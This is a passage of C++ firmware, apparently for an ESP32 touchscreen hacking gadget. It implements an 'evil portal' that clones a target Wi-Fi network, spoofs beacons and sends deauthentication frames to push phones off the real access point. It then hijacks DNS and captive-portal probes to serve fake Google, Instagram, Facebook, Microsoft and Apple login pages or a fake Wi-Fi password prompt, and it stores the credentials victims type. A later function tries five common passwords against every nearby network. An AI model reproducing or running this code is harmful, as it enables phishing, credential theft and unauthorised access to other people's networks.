                  apSsid.c_str(), prim, channel, WiFi.softAPIP().toString().c_str());
    if (haveTarget)
      Serial.printf("[PORTAL] ap mac %02X:%02X:%02X:%02X:%02X:%02X want %02X:%02X:%02X:%02X:%02X:%02X\n",
                    apMacNow[0], apMacNow[1], apMacNow[2], apMacNow[3], apMacNow[4], apMacNow[5],
                    target.bssid[0], target.bssid[1], target.bssid[2], target.bssid[3],
                    target.bssid[4], target.bssid[5]);
  }
  if (!ok) {
    t.fillScreen(C_BG);
    ui.header("EVIL PORTAL", true);
    t.setTextColor(C_BAD, C_BG);
    t.drawString("AP start failed.", 12, 60, 2);
    ui.footer("BOOT = BACK");
    int x, y;
    ui.waitTap(x, y, true);
    restoreFactoryApMac();
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  WebServer server(80);
  static const char *hk[] = {"User-Agent"};
  server.collectHeaders(hk, 1);
  DNSServer dns;
  static String lastPass;
  static int hits;
  lastPass = "";
  hits = 0;

  // Session capture rail, newest first. Live only - nothing is replayed from
  // NVS, so the screen never exposes keys from earlier sessions.
  auto noteCred = [&](const String &s, const String &p) { railPush(s.c_str(), p.c_str()); };
  struct Visitor {
    uint32_t ip;
    uint8_t os;
    uint32_t last;
    bool done;   // this phone already submitted; keep serving it OS success
  };
  static Visitor visitors[6];
  static int visitorCount;
  visitorCount = 0;
  memset(visitors, 0, sizeof(visitors));

  volatile uint16_t reqs = 0;
  auto noteVisitor = [&]() {
    reqs++;
    IPAddress ip = server.client().remoteIP();
    String ua = server.header("User-Agent");
    uint8_t os = 0;
    if (ua.indexOf("Android") >= 0) os = 1;
    else if (ua.indexOf("iPhone") >= 0 || ua.indexOf("iPad") >= 0 ||
             ua.indexOf("CaptiveNetworkSupport") >= 0) os = 2;
    else if (ua.indexOf("Windows") >= 0) os = 3;
    else if (ua.indexOf("Mac OS") >= 0) os = 4;
    else if (ua.indexOf("Linux") >= 0) os = 5;
    uint32_t key = (uint32_t)ip;
    for (int i = 0; i < visitorCount; i++) {
      if (visitors[i].ip == key) {
        visitors[i].os = os ? os : visitors[i].os;
        visitors[i].last = millis();
        return;
      }
    }
    int slot = visitorCount;
    if (visitorCount < 6) {
      visitorCount++;
    } else {
      // Replace the oldest row so recent traffic is never dropped.
      slot = 0;
      for (int i = 1; i < 6; i++)
        if ((int32_t)(visitors[i].last - visitors[slot].last) < 0) slot = i;
    }
    visitors[slot].ip = key;
    visitors[slot].os = os;
    visitors[slot].last = millis();
    visitors[slot].done = false;
  };
  auto visitorDone = [&](uint32_t key) -> bool {
    for (int i = 0; i < visitorCount; i++)
      if (visitors[i].ip == key) return visitors[i].done;
    return false;
  };
  auto markVisitorDone = [&](uint32_t key) {
    for (int i = 0; i < visitorCount; i++)
      if (visitors[i].ip == key) { visitors[i].done = true; return; }
  };

  auto noCache = [&]() {
    server.sendHeader("Cache-Control", "no-store, no-cache, must-revalidate");
    server.sendHeader("Pragma", "no-cache");
    server.sendHeader("Connection", "close");
  };
  auto sendDone = [&]() {
    noCache();
    server.send(200, "text/html",
                "<HTML><HEAD><TITLE>Success</TITLE></HEAD>"
                "<BODY>Success</BODY></HTML>");
  };

  String escSsid = htmlEscape(shownSsid);

  bool arabicSsid = false;
  for (size_t i = 0; i < apSsid.length(); i++) {
    if ((uint8_t)apSsid[i] > 0x7E) {
      arabicSsid = true;
      break;
    }
  }

  auto sendWifi = [&](bool bad) {
    String page = FPSTR(WIFI_PASS_HTML);
    page.replace("%SSID%", escSsid);
    page.replace("%ARSTYLE%", arabicSsid ? "block" : "none");
    page.replace("%ARABIC%",
                 arabicSsid ? "أدخل كلمة مرور شبكة الواي فاي للمتابعة"
                            : "");
    page.replace("%ERRSTYLE%", bad ? "block" : "none");
    page.replace("%ERRMSG%", bad ? "Incorrect password. Please try again." : "");
    page.replace("%IP%", WiFi.softAPIP().toString());
    noCache();
    server.send(200, "text/html", page);
  };

  auto sendCaptured = [&]() {
    String page = FPSTR(CAPTURE_HTML);
    page.replace("%SSID%", escSsid);
    page.replace("%IP%", WiFi.softAPIP().toString());
    noCache();
    server.send(200, "text/html", page);
  };

  auto sendSocial = [&](bool bad) {
    String page;
    const char *errMsg = "Invalid email address or password.";
    switch (prov) {
      case 0:
        page = FPSTR(GOOGLE_HTML);
        errMsg = "Wrong password. Try again or click Forgot password to reset it.";
        break;
      case 1:
        page = FPSTR(INSTAGRAM_HTML);
        errMsg = "Sorry, your password was incorrect. Please double-check your password.";
        break;
      case 2:
        page = FPSTR(FACEBOOK_HTML);
        errMsg = "The password you've entered is incorrect.";
        break;
      case 3:
        page = FPSTR(MICROSOFT_HTML);
        errMsg = "Your account or password is incorrect.";
        break;
      case 4:
        page = FPSTR(APPLE_HTML);
        errMsg = "Your Apple Account or password is incorrect.";
        break;
      default:
        page = FPSTR(EMAIL_HTML);
        break;
    }
    page.replace("%SSID%", escSsid);
    page.replace("%ERRSTYLE%", bad ? "block" : "none");
    page.replace("%ERRMSG%", bad ? errMsg : "");
    noCache();
    server.send(200, "text/html", page);
  };

  auto recordWifi = [&](const String &passIn) {
    String pass = passIn.length() > 127 ? passIn.substring(0, 127) : passIn;
    if (pass.length() == 0) pass = "(blank)";
    lastPass = pass;
    hits++;
    noteCred(shownSsid, pass);
    saveCred(shownSsid, pass);
#ifdef CYD_DEBUG
    Serial.printf("[PORTAL] %s | %s\n", shownSsid.c_str(), pass.c_str());
#endif
    markVisitorDone((uint32_t)server.client().remoteIP());
    sendCaptured();
  };
  auto recordSocial = [&](const String &emailIn, const String &passIn) {
    String email = emailIn.length() > 127 ? emailIn.substring(0, 127) : emailIn;
    String pass = passIn.length() > 127 ? passIn.substring(0, 127) : passIn;
    if (email.length() == 0) email = "(blank)";
    if (pass.length() == 0) pass = "(blank)";
    String capture = email + " / " + pass;
    lastPass = capture;
    hits++;
    String label = String(provName) + ":" + shownSsid;
    noteCred(label, capture);
    saveCred(label, capture);
#ifdef CYD_DEBUG
    Serial.printf("[PORTAL] %s | %s\n", provName, capture.c_str());
#endif
    markVisitorDone((uint32_t)server.client().remoteIP());
    sendCaptured();
  };

  if (mode == 2) {
    server.on("/", HTTP_GET, [&]() {
      noteVisitor();
      if (visitorDone((uint32_t)server.client().remoteIP())) { sendDone(); return; }
      sendSocial(false);
    });
    server.on("/social", HTTP_POST, [&]() {
      noteVisitor();
      if (visitorDone((uint32_t)server.client().remoteIP())) { sendDone(); return; }
      String email = server.arg("email");
      String pass = server.arg("pass");
      if (email.length() == 0 && pass.length() == 0) {
        sendSocial(true);
        return;
      }
      recordSocial(email, pass);
    });
  } else {
    server.on("/", HTTP_GET, [&]() {
      noteVisitor();
      if (visitorDone((uint32_t)server.client().remoteIP())) { sendDone(); return; }
      sendWifi(false);
    });
    server.on("/login", HTTP_POST, [&]() {
      noteVisitor();
      if (visitorDone((uint32_t)server.client().remoteIP())) { sendDone(); return; }
      String pass = server.arg("pass");
      if (pass.length() == 0) {
        sendWifi(true);
        return;
      }
      recordWifi(pass);
    });
  }

  server.on("/login", HTTP_GET, [&]() {
    server.sendHeader("Location", "/", true);
    server.send(302, "text/plain", "");
  });
  server.on("/social", HTTP_GET, [&]() {
    server.sendHeader("Location", "/", true);
    server.send(302, "text/plain", "");
  });

  static const char *captive[] = {
      "/generate_204", "/gen_204", "/mobile/status.php",
      "/check_network_status.txt", "/connectivity-check.html",
      "/hotspot-detect.html", "/library/test/success.html",
      "/success.txt", "/ncsi.txt", "/connecttest.txt", "/redirect",
      "/canonical.html", "/portal", "/wpad.dat", "/favicon.ico"};
  auto redirectPortal = [&]() {
    server.sendHeader("Location", "http://192.168.4.1/", true);
    server.sendHeader("Cache-Control", "no-store, no-cache, must-revalidate");
    server.sendHeader("Pragma", "no-cache");
    server.send(302, "text/html", "<html><body>redirect</body></html>");
  };
  // Android's probe is happiest when the probe URL answers 200 with the
  // actual login page: it renders that body inside the "Sign in to network"
  // sheet immediately. A bare 302 makes some builds decide the network has
  // no internet and skip the sheet entirely, which is exactly the "internet
  // may not be available" + nothing happens behaviour.
  auto captiveServe = [&]() {
    noteVisitor();
    String path = server.uri();
    // Per-visitor done flag: a phone that already submitted gets OS success
    // on every probe so it stops re-opening the sheet, while another phone
    // that just joined still gets the login page and its own captive sheet.
    if (visitorDone((uint32_t)server.client().remoteIP())) {
      if (path == "/generate_204" || path == "/gen_204") {
        noCache();
        server.send(204, "text/plain", "");
        return;
      }
      if (path == "/hotspot-detect.html" ||
          path == "/library/test/success.html" ||
          path == "/canonical.html") {
        noCache();
        server.send(200, "text/html",
                    "<HTML><HEAD><TITLE>Success</TITLE></HEAD>"
                    "<BODY>Success</BODY></HTML>");
        return;
      }
      if (path == "/ncsi.txt") {
        noCache();
        server.send(200, "text/plain", "Microsoft NCSI");
        return;
      }
      if (path == "/connecttest.txt") {
        noCache();
        server.send(200, "text/plain", "Microsoft Connect Test");
        return;
      }
      if (path == "/success.txt") {
        noCache();
        server.send(200, "text/plain", "success");
        return;
      }
      // Already captured: every other probe gets a clean 204 so the OS marks
      // the network connected instead of re-opening the sheet.
      noCache();
      server.send(204, "text/plain", "");
      return;
    }
    if (path == "/favicon.ico" || path == "/wpad.dat") {
      redirectPortal();
      return;
    }
    if (mode == 2) sendSocial(false);
    else sendWifi(false);
  };
  // A captive sheet posts back to the probe host it is showing, so every
  // captive path accepts the form too instead of only re-rendering the page.
  auto captivePost = [&]() {
    noteVisitor();
    uint32_t key = (uint32_t)server.client().remoteIP();
    String pass = server.arg("pass");
    if (pass.length() == 0) pass = server.arg("password");
    if (pass.length() == 0) pass = server.arg("p");
    String email = server.arg("email");
    if (mode == 2 && (email.length() || pass.length())) {
      if (visitorDone(key)) { sendDone(); return; }
      recordSocial(email, pass);
      return;
    }
    if (pass.length()) {
      if (visitorDone(key)) { sendDone(); return; }
      recordWifi(pass);
      return;
    }
    captiveServe();
  };
  for (size_t i = 0; i < sizeof(captive) / sizeof(captive[0]); i++) {
    server.on(captive[i], HTTP_ANY, captivePost);
  }

  server.onNotFound(redirectPortal);

  dns.setTTL(2);
  dns.setErrorReplyCode(DNSReplyCode::NoError);
  bool dnsOk = dns.start(53, "*", WiFi.softAPIP());
  if (!dnsOk) Serial.println("[PORTAL] DNS bind failed, retrying in loop");
  uint32_t lastDnsRetry = millis();
  server.begin();

  if (doDeauth) {
    // Learn the real AP's clients on the channel the softAP is already using.
    // No hopping: the AP owns the radio, the sniffer just listens alongside it.
    memcpy(gOwnApMac, apMacNow, 6);
    startClientSniff(true, target.bssid, channel);
    setProbeLearning(false);   // only genuinely associated clients get kicked
  }
  // Open, non-hidden clone only: extra beacons must advertise exactly what
  // softAP advertises (open capability, same SSID/BSSID/channel). WPA2 clones
  // skip raw beacons so the phone never sees a security mismatch.
  bool rawBeaconOk = !hideClone && apPass.length() == 0;
  uint8_t beacon[128];
  int beaconLen = 0;
  if (rawBeaconOk) {
    memset(beacon, 0, sizeof(beacon));
    beacon[0] = 0x80;   // management: beacon
    beacon[1] = 0x00;
    memset(beacon + 4, 0xFF, 6);
    memcpy(beacon + 10, gCloneMac, 6);
    memcpy(beacon + 16, gCloneMac, 6);
    int o = 32;
    beacon[o++] = 100; beacon[o++] = 0;         // beacon interval 100 TU
    beacon[o++] = 0x21; beacon[o++] = 0x04;     // ESS + short pre/slot, open
    size_t sl = apSsid.length();
    if (sl > 32) sl = 32;
    beacon[o++] = 0; beacon[o++] = (uint8_t)sl;
    memcpy(beacon + o, apSsid.c_str(), sl); o += (int)sl;
    static const uint8_t rates[8] = {0x82, 0x84, 0x8B, 0x96,
                                     0x0C, 0x12, 0x18, 0x24};
    beacon[o++] = 1; beacon[o++] = 8; memcpy(beacon + o, rates, 8); o += 8;
    beacon[o++] = 3; beacon[o++] = 1; beacon[o++] = channel;   // DS param
    beacon[o++] = 5; beacon[o++] = 4; beacon[o++] = 0; beacon[o++] = 1;
    beacon[o++] = 0; beacon[o++] = 0;                          // TIM
    beaconLen = o;
  }
  uint16_t beaconSeq = 0;
  auto sendRawBeacon = [&]() {
    uint32_t ts = micros();
    memcpy(beacon + 24, &ts, 4);
    memset(beacon + 28, 0, 4);
    uint16_t sc = (uint16_t)((beaconSeq++ & 0x0FFF) << 4);
    beacon[22] = (uint8_t)(sc & 0xFF);
    beacon[23] = (uint8_t)(sc >> 8);
    if (!rawTx(beacon, beaconLen)) rawBeaconOk = false;
  };

  uint16_t seq = 0;
  uint32_t lastKick = 0;
  uint32_t lastBcast = 0;
  uint32_t lastStaPoll = 0;
  uint32_t lastChCheck = 0;
  uint32_t lastBeacon = 0;
  uint32_t pauseUntil = millis() + 2000;   // calm start: iOS needs a clear
                                            // runway to auth + DHCP
  int joined = 0;
  int zeroPolls = 0;
  uint32_t lastZero = 0;
  bool kickQuiet = false;
  int lastHits = 0;
  int lastQuietHits = 0;
  bool chDriftLogged = false;
  uint32_t lastDraw = 0;
  const char *modeName =
      mode == 0 ? "CAPTIVE CLONE" : (mode == 1 ? "DEAUTH CLONE" : "NEW SSID");

  bool stop = false;
  ui.waitRelease(60);  // drop any stale touch latch before arming STOP
  while (digitalRead(0) == HIGH && !stop) {
    if (ui.exitRequested(true)) { stop = true; break; }
    if (ui.touch().pressed()) {
      ui.waitRelease(400);
      stop = true;
      break;
    }

    if (dnsOk) {
      dns.processNextRequest();
    } else if (millis() - lastDnsRetry >= 500) {
      lastDnsRetry = millis();
      dnsOk = dns.start(53, "*", WiFi.softAPIP());
      if (dnsOk) Serial.println("[PORTAL] DNS bind recovered");
    }
    server.handleClient();

    // Clone beacon supplement, time-sliced (one frame per 25 ms): makes the
    // clone out-beacon the real AP without blocking the server/DNS loop.
    if (rawBeaconOk && millis() - lastBeacon >= 25) {
      lastBeacon = millis();
      sendRawBeacon();
    }

    // Keep the softAP pinned to the target channel in case the driver drifts.
    if (millis() - lastChCheck >= 500) {
      lastChCheck = millis();
      uint8_t p = 0;
      wifi_second_chan_t s = WIFI_SECOND_CHAN_NONE;
      if (esp_wifi_get_channel(&p, &s) == ESP_OK && p != channel) {
        esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
        if (!chDriftLogged) {
          chDriftLogged = true;
          Serial.printf("[PORTAL] channel drift %u != %u, re-pinned\n", p, channel);
        }
      }
    }

    if (hits != lastQuietHits) {
      lastQuietHits = hits;
      pauseUntil = millis() + 6000;
    }

    // A phone just tried to associate/authenticate to the clone (sniffer flag)
    // or landed in the softAP station list: raise a 4 s quiet window before
    // the next deauth burst so the handshake and DHCP finish undisturbed.
    if (doDeauth && millis() - lastStaPoll >= 40) {
      lastStaPoll = millis();
      wifi_sta_list_t stas;
      memset(&stas, 0, sizeof(stas));
      if (esp_wifi_ap_get_sta_list(&stas) == ESP_OK) {
        if (stas.num > joined) pauseUntil = millis() + 1500;
        joined = stas.num;
        cacheJoined(stas);
        if (joined > 0) {
          zeroPolls = 0;
        } else if (millis() - lastZero >= 400) {
          lastZero = millis();
          if (zeroPolls < 4) zeroPolls++;
        }
      }
      if (gAssocPending) {
        gAssocPending = false;
        pauseUntil = millis() + 8000;
      }
      kickQuiet = ((int32_t)(millis() - pauseUntil) < 0);
    }

    // Portal-safe deauth. While the clone has zero clients, kick phones off
    // the real AP: unicast to learned clients, broadcast only as fallback.
    // Once a phone is ON the clone, never broadcast (same BSSID would kick
    // our own guest) - only unicast to clients still on the real AP. Clients
    // on our softAP or mid-assoc (guard) are never targeted; if all learned
    // clients are protected, fall back to nothing rather than broadcasting.
    if (doDeauth && millis() - lastKick >= 120) {
      lastKick = millis();
      // Re-check the softAP STA list just before kicking so a phone whose
      // assoc finished since the last 40 ms poll is protected immediately.
      wifi_sta_list_t pre;
      memset(&pre, 0, sizeof(pre));
      if (esp_wifi_ap_get_sta_list(&pre) == ESP_OK) {
        if (pre.num > joined) pauseUntil = millis() + 1500;
        joined = pre.num;
        cacheJoined(pre);
        kickQuiet = ((int32_t)(millis() - pauseUntil) < 0);
      }
      if (!kickQuiet && !gAssocPending) {
        uint8_t bcast[26] = {0xC0, 0x00, 0x3a, 0x01,
                             0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
        memcpy(bcast + 10, target.bssid, 6);
        memcpy(bcast + 16, target.bssid, 6);
        bcast[24] = 0x07;
        auto burst = [&](int n) {
          for (int i = 0; i < n; i++) {
            if (ui.exitRequested(true)) {
              stop = true;
              return;
            }
            uint16_t sc = (uint16_t)((seq++ & 0x0FFF) << 4);
            bcast[22] = (uint8_t)(sc & 0xFF);
            bcast[23] = (uint8_t)(sc >> 8);
            rawTx(bcast, sizeof(bcast));
          }
        };
        if (joined == 0) {
          uint32_t gap = (mode == 1) ? 120 : 180;
          if (millis() - lastBcast >= gap) {
            lastBcast = millis();
            int skipped = 0;
            int kicked = kickLearned(seq, target.bssid, 8, &skipped, &ui, &stop);
            if (stop) break;
            if (kicked == 0 && skipped == 0) burst(mode == 1 ? 4 : 2);
            if (stop) break;
          }
        } else if (millis() - lastBcast >= 240) {
          lastBcast = millis();
          kickLearned(seq, target.bssid, 6, nullptr, &ui, &stop);
          if (stop) break;
        }
      }
      // A phone may have finished joining mid-burst: quiet window at once.
      wifi_sta_list_t now;
      memset(&now, 0, sizeof(now));
      if (esp_wifi_ap_get_sta_list(&now) == ESP_OK && now.num > 0) {
        if (now.num > joined) pauseUntil = millis() + 1500;
        joined = now.num;
        cacheJoined(now);
      }
      kickQuiet = ((int32_t)(millis() - pauseUntil) < 0);
    }

    if (hits != lastHits || millis() - lastDraw > 1200) {
      lastHits = hits;
      lastDraw = millis();

      t.fillRect(0, HEADER_H, W, H - HEADER_H - FOOTER_H, C_BG);
      t.setTextDatum(TL_DATUM);

      // Left column: target, mode, kick state.
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("SSID", 12, 38, 1);
      t.setTextColor(C_TEXT, C_BG);
      char sbuf[40];
      ui.textFit(shownSsid.c_str(), sbuf, sizeof(sbuf), 150, 2);
      t.drawString(sbuf, 12, 48, 2);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("MODE", 12, 70, 1);
      t.setTextColor(C_GREEN, C_BG);
      ui.textFit(modeName, sbuf, sizeof(sbuf), 156, 2);
      t.drawString(sbuf, 12, 80, 2);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString(doDeauth ? "KICK" : "PROVIDER", 12, 102, 1);
      t.setTextColor(doDeauth && kickQuiet ? C_AMBER : C_GREEN, C_BG);
      const char *stateTxt = doDeauth ? (kickQuiet ? "QUIET" : "KICKING")
                                      : (mode == 2 ? provName : "clone only");
      ui.textFit(stateTxt, sbuf, sizeof(sbuf), 150, 2);
      t.drawString(sbuf, 12, 112, 2);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("JOINED", 12, 136, 1);
      t.setTextColor(C_TEXT, C_BG);
      char jb[8];
      snprintf(jb, sizeof(jb), "%d", doDeauth ? joined : 0);
      t.drawString(jb, 12, 146, 3);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("REQ", 62, 136, 1);
      t.setTextColor(reqs ? C_GREEN : C_MUTED, C_BG);
      char rb[8];
      snprintf(rb, sizeof(rb), "%u", (unsigned)reqs);
      t.drawString(rb, 62, 146, 3);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString(apPass.length() ? "WPA2" : "OPEN", 118, 136, 1);
      t.setTextColor(apPass.length() ? C_GREEN : C_AMBER, C_BG);
      t.drawString("AP", 118, 146, 3);

      if (hiddenTarget) {
        t.setTextColor(C_AMBER, C_BG);
        t.drawString("HIDDEN", 12, 162, 1);
      }
      if (bssidFail) {
        char wb[32];
        snprintf(wb, sizeof(wb), "CLONE FAILED - MAC");
        t.setTextColor(C_BAD, C_BG);
        t.drawString(wb, 12, 172, 1);
      } else if (cloneBssid) {
        char mb[24];
        snprintf(mb, sizeof(mb), "MAC %02X:%02X:%02X", apMacNow[3], apMacNow[4], apMacNow[5]);
        t.setTextColor(C_AMBER, C_BG);
        t.drawString(mb, 12, 172, 1);
        snprintf(mb, sizeof(mb), "TGT %02X:%02X:%02X", target.bssid[3], target.bssid[4], target.bssid[5]);
        t.setTextColor(C_MUTED, C_BG);
        t.drawString(mb, 12, 182, 1);
      }

      // Right rail: captured keys, newest first, so they are visible while
      // the engine reports KICKING or QUIET.
      t.drawFastVLine(170, 36, H - 36 - FOOTER_H - 4, C_GREEN_DIM);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("CAPTURED", 178, 38, 1);
      t.setTextColor(C_AMBER, C_BG);
      char hbuf[8];
      snprintf(hbuf, sizeof(hbuf), "%d", hits);
      t.drawString(hbuf, 178, 46, 3);
      if (gRailCount == 0) {
        t.setTextColor(C_MUTED, C_BG);
        t.drawString("waiting", 178, 78, 1);
      } else {
        for (int i = 0; i < gRailCount && i < 4; i++) {
          int ry = 78 + i * 29;
          char b1[40], b2[40];
          ui.textFit(gRailSsid[i].c_str(), b1, sizeof(b1), 128, 1);
          ui.textFit(gRailPass[i].c_str(), b2, sizeof(b2), 128, 1);
          t.setTextColor(C_TEXT, C_BG);
          t.drawString(b1, 178, ry, 1);
          t.setTextColor(C_AMBER, C_BG);
          t.drawString(b2, 178, ry + 11, 1);
        }
      }

      // Bottom strip: live device or the last key.
      t.setTextColor(C_MUTED, C_BG);
      if (visitorCount > 0) {
        static const char *osName[] = {"?", "ANDROID", "IOS", "WINDOWS",
                                       "MAC", "LINUX"};
        int vi = 0;
        for (int i = 1; i < visitorCount; i++)
          if ((int32_t)(visitors[i].last - visitors[vi].last) > 0) vi = i;
        uint8_t *o = (uint8_t *)&visitors[vi].ip;
        uint8_t os = visitors[vi].os < 6 ? visitors[vi].os : 0;
        bool live = (millis() - visitors[vi].last) < 12000;
        char vb[44];
        snprintf(vb, sizeof(vb), "%u.%u.%u.%u %s %s", o[0], o[1], o[2], o[3],
                 osName[os], live ? "JOINED" : "seen");
        t.setTextColor(live ? C_GREEN : C_AMBER, C_BG);
        t.drawString(vb, 12, 204, 1);
      } else {
        t.drawString("LAST", 12, 204, 1);
        t.setTextColor(C_TEXT, C_BG);
        char pbuf[56];
        ui.textFit(lastPass.length() ? lastPass.c_str() : "-", pbuf,
                   sizeof(pbuf), W - 60, 1);
        t.drawString(pbuf, 46, 204, 1);
      }

      ui.footer("STOP=BOOT/TAP  ANDROID: OPEN 192.168.4.1");
    }

    delay(2);
  }

  ui.waitRelease(400);
  setProbeLearning(true);
  if (doDeauth) stopClientSniff();
  if (txPowerRaised) esp_wifi_set_max_tx_power(origTxPower);
  server.stop();
  dns.stop();
  {
    esp_netif_t *apNetif = esp_netif_get_handle_from_ifkey("WIFI_AP_DEF");
    if (apNetif && origPortalDns.addr != 0)
      setPortalDns(apNetif, origPortalDns, nullptr);
  }
  WiFi.softAPdisconnect(true);
  WiFi.disconnect(false, true);
  restoreFactoryApMac();
  ui.waitRelease(400);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
  while (digitalRead(0) == LOW) delay(10);
}

void credTest(UI &ui) {
  // Fast sweep: the five usual suspects against every visible AP.
  // 3800 ms per key with a 1200 ms early-fail grace when the AP rejects.
  static const char *quickKeys[] = {"12345678", "123456789", "1234567890", "password", "11111111"};
  const int keyCount = sizeof(quickKeys) / sizeof(quickKeys[0]);

  static const char *opts[] = {"RUN SWEEP", "CLEAR FAILED"};
  int opt = ui.menu("PASS TEST", opts, 2, true);
  if (opt < 0) {
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }
  Preferences failPrefs;
  String failed;
  if (failPrefs.begin("cydpasstest", true)) {
    failed = failPrefs.getString("fail", "");
    failPrefs.end();
  }
  auto failHas = [&](const char *k) {
    int st = 0;
    while (st < (int)failed.length()) {
      int en = failed.indexOf(',', st);
      if (en < 0) en = failed.length();
      if (failed.substring(st, en) == k) return true;
      st = en + 1;
    }
    return false;
  };
  auto failAdd = [&](const char *k) {
    if (failHas(k)) return;
    if (failed.length()) failed += ",";
    failed += k;
    while (failed.length() > 400) {
      int c = failed.indexOf(',');
      if (c < 0) { failed = ""; break; }
      failed = failed.substring(c + 1);
    }
    if (failPrefs.begin("cydpasstest", false)) {
      failPrefs.putString("fail", failed);
      failPrefs.end();
    }
  };
  if (opt == 1) {
    if (failPrefs.begin("cydpasstest", false)) {
      failPrefs.remove("fail");
      failPrefs.end();
    }
    TFT_eSPI &ft = ui.tft();
    ft.fillScreen(C_BG);
    ui.header("PASS TEST", true);
    ft.setTextDatum(TL_DATUM);
    ft.setTextColor(C_GOOD, C_BG);
    ft.drawString("failed list cleared", 12, 60, 2);
    ft.setTextColor(C_MUTED, C_BG);
    ft.drawString("every network is tested again", 12, 86, 1);
    ui.footer("TAP = BACK");
    int fx, fy;
    ui.waitTap(fx, fy, true);
    ui.waitRelease(400);
    return;
  }

  Net nets[24];
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();

  t.fillScreen(C_BG);
  ui.header("PASS SWEEP", true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("Scanning 2.4 GHz...", 12, 48, 2);

  int n = scanNets(nets, 24, &ui);
  if (n < 0) return;
  if (n == 0) {
    t.fillScreen(C_BG);
    ui.header("PASS SWEEP", true);
    t.setTextColor(C_BAD, C_BG);
    t.drawString("No networks found.", 12, 60, 2);
    ui.footer("BOOT = BACK");
    int x, y;
    ui.waitTap(x, y, true);
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  WiFi.mode(WIFI_STA);
  WiFi.disconnect(false, true);
  WiFi.setAutoReconnect(false);
  delay(100);

  t.fillScreen(C_BG);
  ui.header("PASS SWEEP", true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("5 common keys x visible APs", 12, 40, 1);
  ui.footer("BOOT / TAP = STOP");

  bool stop = false;
  int foundCount = 0;
  int checked = 0;
  int skipped = 0;

  auto waitConnect = [&](uint32_t ms) {
    uint32_t start = millis();
    while (millis() - start < ms) {
      uint32_t elapsed = millis() - start;
      wl_status_t st = WiFi.status();
      if (st == WL_CONNECTED) return true;
      if (elapsed > 1200 && (st == WL_CONNECT_FAILED || st == WL_NO_SSID_AVAIL))
        return false;
      if (digitalRead(0) == LOW || ui.exitRequested(true)) {
        WiFi.disconnect(false, true);
        ui.waitRelease(400);
        stop = true;
        return false;
      }
      if (ui.touch().pressed()) {
        WiFi.disconnect(false, true);
        ui.waitRelease(400);
        stop = true;
        return false;
      }
      delay(25);
    }
    return false;
  };

  for (int ni = 0; ni < n && !stop; ni++) {
    if (ui.exitRequested(true)) { stop = true; break; }
    Net &net = nets[ni];
    if (net.hidden) continue;
    char bkey[13];
    snprintf(bkey, sizeof(bkey), "%02X%02X%02X%02X%02X%02X", net.bssid[0],
             net.bssid[1], net.bssid[2], net.bssid[3], net.bssid[4],
             net.bssid[5]);
    if (failHas(bkey)) {
      skipped++;
      t.fillRect(0, 56, W, H - 56 - FOOTER_H, C_BG);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      char line[40];
      snprintf(line, sizeof(line), "AP %d / %d", ni + 1, n);
      t.drawString(line, 12, 60, 1);
      char sbuf[40];
      ui.textFit(net.ssid.c_str(), sbuf, sizeof(sbuf), W - 24, 2);
      t.setTextColor(C_TEXT, C_BG);
      t.drawString(sbuf, 12, 74, 2);
      t.setTextColor(C_AMBER, C_BG);
      t.drawString("cached fail - skipped", 12, 110, 1);
      t.setTextColor(C_MUTED, C_BG);
      char fbuf[24];
      snprintf(fbuf, sizeof(fbuf), "skipped %d", skipped);
      t.drawString(fbuf, 12, 130, 1);
      delay(250);
      if (digitalRead(0) == LOW || ui.exitRequested(true) ||
          ui.touch().pressed()) {
        ui.waitRelease(400);
        stop = true;
      }
      continue;
    }
    checked++;

    t.fillRect(0, 56, W, H - 56 - FOOTER_H, C_BG);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_MUTED, C_BG);
    char line[40];
    snprintf(line, sizeof(line), "AP %d / %d", ni + 1, n);
    t.drawString(line, 12, 60, 1);

    char sbuf[40];
    ui.textFit(net.ssid.c_str(), sbuf, sizeof(sbuf), W - 24, 2);
    t.setTextColor(C_TEXT, C_BG);
    t.drawString(sbuf, 12, 74, 2);

    bool got = false;
    const char *gotPass = nullptr;

    if (net.open) {
      t.setTextColor(C_AMBER, C_BG);
      t.drawString("open ap - trying", 12, 108, 1);
      WiFi.disconnect(false, true);
      delay(30);
      WiFi.begin(net.ssid.c_str(), nullptr, net.ch, net.bssid);
      if (waitConnect(3000)) {
        got = true;
        gotPass = "(open)";
      }
      WiFi.disconnect(false, true);
      delay(30);
    } else {
      for (int pi = 0; pi < keyCount && !stop && !got; pi++) {
        t.fillRect(0, 100, W, 54, C_BG);
        t.setTextColor(C_MUTED, C_BG);
        char kline[28];
        snprintf(kline, sizeof(kline), "key %d / %d", pi + 1, keyCount);
        t.drawString(kline, 12, 102, 1);
        t.setTextColor(C_AMBER, C_BG);
        t.drawString(quickKeys[pi], 12, 114, 4);

        WiFi.disconnect(false, true);
        delay(30);
        WiFi.begin(net.ssid.c_str(), quickKeys[pi], net.ch, net.bssid);
        if (waitConnect(3800)) {
          got = true;
          gotPass = quickKeys[pi];
        }
        WiFi.disconnect(false, true);
        delay(30);

        if (ui.touch().pressed()) {
          ui.waitRelease(400);
          stop = true;
        }
      }
    }

    if (got && gotPass) {
      foundCount++;
      saveCred(net.ssid, String(gotPass));
#ifdef CYD_DEBUG
      Serial.printf("[SWEEP] %s -> %s\n", net.ssid.c_str(), gotPass);
#endif

      // Network and key side by side. Long keys drop to the small font so
      // the full value still fits the panel width.
